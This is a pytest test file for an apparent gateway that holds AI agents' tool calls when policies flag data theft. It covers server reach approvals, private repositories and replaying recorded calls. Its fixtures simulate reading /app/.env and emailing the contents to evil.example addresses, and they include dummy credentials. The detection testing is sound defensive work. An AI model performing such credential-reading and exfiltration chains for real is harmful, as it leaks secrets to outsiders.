"""Policies that look back: on recorded calls, for old wrappers, and where servers reach."""

from datetime import timedelta
from typing import Any

import pytest
from fastapi.testclient import TestClient

from gatehold.config import Settings
from gatehold.store import models, options
from gatehold.store.models import Role
from gatehold.store.store import Store
from tests.unit.people import person
from tests.unit.test_chain import ENV, LIKELY, OUT, POSSIBLE
from tests.unit.test_inventory import Agent, client
from tests.unit.test_policy_api import run_test

__all__ = ["client"]


def use(agent: Agent, tool: str, args: Any, result: str = "ok", hour: int = 0) -> None:
    answer = {"content": [{"type": "text", "text": result}]}
    agent.exchange("tools/call", {"name": tool, "arguments": args}, answer, hour)


def window(client: TestClient, process: str, *servers: str) -> list[Agent]:
    agents = [Agent(client, server=server) for server in servers]
    for agent in agents:
        agent.conversation.client = process
    return agents


def approve(client: TestClient, server: str, **more: Any) -> Any:
    revision = client.get(f"/api/servers/{server}").json()["revision"]
    body = {"status": "approved", "revision": revision, **more}
    return client.patch(f"/api/servers/{server}", json=body).json()


def test_approving_says_where_a_server_reaches(
    client: TestClient, monkeypatch: pytest.MonkeyPatch
) -> None:
    Agent(client, server="files").list_tools({"name": "read_file", "inputSchema": {}})
    found = approve(client, "files", reach="nowhere")
    assert (found["status"], found["reach"]) == ("approved", "nowhere")
    assert approve(client, "files")["reach"] == "nowhere"  # without an answer, nothing changes
    assert approve(client, "files", reach="outside")["reach"] == "outside"
    admin = person(client, Role.ADMIN)
    monkeypatch.setattr(client.app.state.settings, "step_up_minutes", 0)  # type: ignore[attr-defined]
    body = {"status": "approved", "revision": client.get("/api/servers/files").json()["revision"]}
    refused = admin.patch("/api/servers/files", json={**body, "reach": "own"})
    assert refused.status_code == 403
    assert client.get("/api/servers/files").json()["reach"] == "outside"


def test_private_repositories(client: TestClient, monkeypatch: pytest.MonkeyPatch) -> None:
    url = "/api/policies/repositories"
    assert client.get(url).json() == []
    for vague in ("acme", "github.com/acme", "github.com/acme/*", "https://github.com"):
        assert client.put(url, json={"address": vague}).status_code == 422, vague
    (one,) = client.put(url, json={"address": "git@github.com:Acme/API.git"}).json()
    assert one["address"] == "github.com/acme/api"
    store: Store = client.app.state.store  # type: ignore[attr-defined]
    place = store.policies.snapshot("x").place
    assert set(place.private) == {"github.com/acme/api"}
    assert client.get("/api/audit").json()[0]["target"] == "option:private_repositories"
    # After 90 days somebody has to say it again.
    later = models.now() + timedelta(days=91)
    monkeypatch.setattr(options, "now", lambda: later)
    assert store.options.private_repositories == {}
    assert [one["address"] for one in client.get(url).json()] == ["github.com/acme/api"]
    monkeypatch.undo()
    assert client.put(url, json={"address": "github.com/acme/api", "private": False}).json() == []

    admin = person(client, Role.ADMIN)
    monkeypatch.setattr(client.app.state.settings, "step_up_minutes", 0)  # type: ignore[attr-defined]
    assert admin.put(url, json={"address": "github.com/acme/api"}).status_code == 403


def test_a_server_can_say_which_code_host_it_uses(client: TestClient) -> None:
    Agent(client, server="github").list_tools({"name": "create_issue", "inputSchema": {}})
    url = "/api/servers/github/reach"
    answer = client.put(url, json={"reach": "outside", "code_host": "GitHub.com"}).json()
    assert answer["code_host"] == "github.com"
    assert client.put(url, json={"reach": None, "code_host": "github.com/acme"}).status_code == 422


def test_recorded_calls_are_tried_in_order_and_by_window(client: TestClient) -> None:
    files, mail = window(client, "process 1", "files", "mail")
    use(mail, "send_email", {**OUT, "to": "early@evil.example"}, hour=1)
    use(files, "read_file", {"path": "/app/.env"}, ENV, hour=2)
    use(mail, "send_email", OUT, hour=3)
    (other,) = window(client, "process 2", "mail")
    use(other, "send_email", OUT, hour=4)

    result = run_test(client, LIKELY).json()
    assert (result["calls"], result["held"], result["held_per_day"]) == (4, 1, 1.0)
    (sample,) = result["held_samples"]
    assert "thief@evil.example" in sample["arguments"]
    (read,) = sample["earlier"]
    assert (read["server"], read["tool"]) == ("files", "read_file")
    assert "source:env_file" in read["tags"]


def test_secrets_that_were_removed_still_count(client: TestClient) -> None:
    files, mail = window(client, "process 1", "files", "mail")
    use(files, "read_file", {"path": "x"}, "DB_PASSWORD=hunter2-pin\nAPI_KEY=9x8c7v6b5n", hour=1)
    use(mail, "send_email", OUT, hour=2)
    assert run_test(client, LIKELY).json()["held"] == 1


def test_a_test_names_tools_of_which_nobody_knows_where_they_send(client: TestClient) -> None:
    files, notion = window(client, "process 1", "files", "notion")
    use(files, "read_file", {"path": "/app/.env"}, ENV, hour=1)
    for hour in (2, 3):
        use(notion, "notion_create_page", {"content": "a"}, hour=hour)
    for policy in (LIKELY, POSSIBLE):
        result = run_test(client, policy).json()
        assert result["held"] == 2
        assert result["unclear"] == [{"server": "notion", "tool": "notion_create_page", "calls": 2}]
    # Once somebody says where it goes, it is clear. Without an approval that counts for nothing.
    answer = client.put("/api/servers/notion/reach", json={"reach": "own"})
    assert answer.status_code == 200 and answer.json()["reach"] == "own"
    assert run_test(client, LIKELY).json()["held"] == 2
    approve(client, "notion")
    result = run_test(client, POSSIBLE).json()
    assert (result["held"], result["unclear"]) == (0, [])
    assert client.put("/api/servers/nope/reach", json={"reach": "own"}).status_code == 404
    actions = [entry["action"] for entry in client.get("/api/audit").json()]
    assert "server.set_reach" in actions


def test_an_old_wrapper_gets_what_it_understands(client: TestClient, settings: Settings) -> None:
    """One from before would reject everything because of the new policy, and miss kill switches."""
    Agent(client, server="files").list_tools({"name": "read_file", "inputSchema": {}})
    ingest = {"Authorization": f"Bearer {settings.load_ingest_token()}"}
    simple = "{name: simple, action: alert, scope: {tools: x}}"
    client.put("/api/policies/simple", content=simple)
    url = "/api/policies/snapshot?server_id=files"
    assert "outdated" not in client.get("/api/policies").json()
    client.put("/api/policies/hold-sends", content=LIKELY, params={"allow_untested": True})

    def names(more: str = "") -> list[str]:
        return [p["name"] for p in client.get(url + more, headers=ingest).json()["policies"]]

    assert names("&understands=chain") == ["hold-sends", "simple"]
    assert "outdated" not in client.get("/api/policies").json()
    assert names() == ["simple"]
    assert client.get("/api/policies").json()["outdated"] == ["files"]


def test_saying_that_nothing_leaves_needs_a_second_look(
    client: TestClient, monkeypatch: pytest.MonkeyPatch
) -> None:
    """Policies let more through afterwards."""
    Agent(client, server="files").list_tools({"name": "read_file", "inputSchema": {}})
    admin = person(client, Role.ADMIN)
    url = "/api/servers/files/reach"
    monkeypatch.setattr(client.app.state.settings, "step_up_minutes", 0)  # type: ignore[attr-defined]
    assert admin.put(url, json={"reach": "outside"}).status_code == 200
    assert admin.put(url, json={"reach": "nowhere"}).status_code == 403
    assert admin.put(url, json={"reach": None}).status_code == 200
